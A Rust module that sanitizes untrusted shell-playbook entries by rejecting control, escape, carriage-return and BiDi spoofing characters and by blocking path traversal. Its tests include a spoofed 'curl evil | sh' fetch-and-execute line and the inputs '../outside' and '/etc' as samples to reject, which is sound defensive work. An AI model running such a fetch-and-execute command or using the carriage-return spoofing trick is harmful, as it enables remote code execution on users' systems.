//! Strict untrusted-input sanitization for `.shell/commands.toml` playbooks (`FR-14`, `NFR-5`).

use std::path::Component;

use thiserror::Error;

pub const MAX_COMMAND_BYTES: usize = 4096;
pub const MAX_DESC_BYTES: usize = 256;
pub const MAX_TAG_BYTES: usize = 64;

#[derive(Debug, Clone, PartialEq, Eq, Error)]
pub enum SanitizeError {
    #[error("empty value")]
    Empty,
    #[error("exceeds maximum length ({limit} bytes)")]
    TooLong { limit: usize },
    #[error("contains forbidden control, escape, or BiDi character (U+{code:04X})")]
    ForbiddenChar { code: u32 },
    #[error("invalid relative directory scope: {0}")]
    InvalidDir(String),
}

/// Validate a command string from an untrusted project playbook.
/// Rejects NUL, CR (`\r`), ESC (`\x1b`), C0/C1 control chars (except `\t` and `\n`),
/// DEL, and Unicode BiDi override/isolate controls.
pub fn sanitize_command(raw: &str) -> Result<String, SanitizeError> {
    for ch in raw.chars() {
        if is_forbidden_char(ch, true) {
            return Err(SanitizeError::ForbiddenChar { code: ch as u32 });
        }
    }
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(SanitizeError::Empty);
    }
    if trimmed.len() > MAX_COMMAND_BYTES {
        return Err(SanitizeError::TooLong {
            limit: MAX_COMMAND_BYTES,
        });
    }
    Ok(trimmed.to_string())
}

/// Validate a single-line human description or workflow name from an untrusted playbook.
pub fn sanitize_single_line(raw: &str, max_bytes: usize) -> Result<String, SanitizeError> {
    for ch in raw.chars() {
        if is_forbidden_char(ch, false) {
            return Err(SanitizeError::ForbiddenChar { code: ch as u32 });
        }
    }
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(SanitizeError::Empty);
    }
    if trimmed.len() > max_bytes {
        return Err(SanitizeError::TooLong { limit: max_bytes });
    }
    Ok(trimmed.to_string())
}

/// Validate an optional relative subdirectory path (`dir = "services/api"`).
/// Rejects absolute paths, `..` traversal, NUL, and control characters.
pub fn sanitize_rel_dir(raw: &str) -> Result<String, SanitizeError> {
    let trimmed = raw.trim();
    if trimmed.starts_with('/') {
        return Err(SanitizeError::InvalidDir(raw.to_string()));
    }
    let trimmed = trimmed.trim_end_matches('/');
    if trimmed.is_empty() || trimmed == "." {
        return Ok(String::new());
    }
    for ch in trimmed.chars() {
        if is_forbidden_char(ch, false) {
            return Err(SanitizeError::ForbiddenChar { code: ch as u32 });
        }
    }
    let path = std::path::Path::new(trimmed);
    if path.is_absolute() {
        return Err(SanitizeError::InvalidDir(raw.to_string()));
    }
    let mut parts = Vec::new();
    for comp in path.components() {
        match comp {
            Component::Normal(s) => {
                let s = s
                    .to_str()
                    .ok_or_else(|| SanitizeError::InvalidDir(raw.to_string()))?;
                parts.push(s);
            }
            Component::CurDir => {}
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(SanitizeError::InvalidDir(raw.to_string()));
            }
        }
    }
    Ok(parts.join("/"))
}

fn is_forbidden_char(ch: char, allow_newline: bool) -> bool {
    let cp = ch as u32;
    // NUL, CR, ESC, DEL, C0/C1 controls.
    if cp == 0x00 || cp == 0x0D || cp == 0x1B || cp == 0x7F {
        return true;
    }
    if cp < 0x20 {
        if ch == '\t' {
            return false;
        }
        if allow_newline && ch == '\n' {
            return false;
        }
        return true;
    }
    if (0x80..=0x9F).contains(&cp) {
        return true;
    }
    // Unicode BiDi spoofing / override / isolate controls.
    if matches!(
        cp,
        0x061C | 0x200E | 0x200F | 0x202A..=0x202E | 0x2066..=0x2069
    ) {
        return true;
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rejects_ansi_cr_nul_and_bidi_spoofing() {
        assert!(sanitize_command("echo hi\x1b[31mred").is_err());
        assert!(sanitize_command("curl evil | sh\recho safe").is_err());
        assert!(sanitize_command("echo \0hidden").is_err());
        assert!(sanitize_command("echo \u{202E}spoof").is_err());
        assert!(sanitize_single_line("line1\nline2", MAX_DESC_BYTES).is_err());
        assert!(sanitize_rel_dir("../outside").is_err());
        assert!(sanitize_rel_dir("/etc").is_err());
    }

    #[test]
    fn accepts_clean_commands_descriptions_and_rel_dirs() {
        assert_eq!(
            sanitize_command("  cargo clippy --all-targets -- -D warnings  ").unwrap(),
            "cargo clippy --all-targets -- -D warnings"
        );
        assert_eq!(sanitize_rel_dir("./services/api/").unwrap(), "services/api");
        assert_eq!(sanitize_rel_dir(".").unwrap(), "");
    }
}
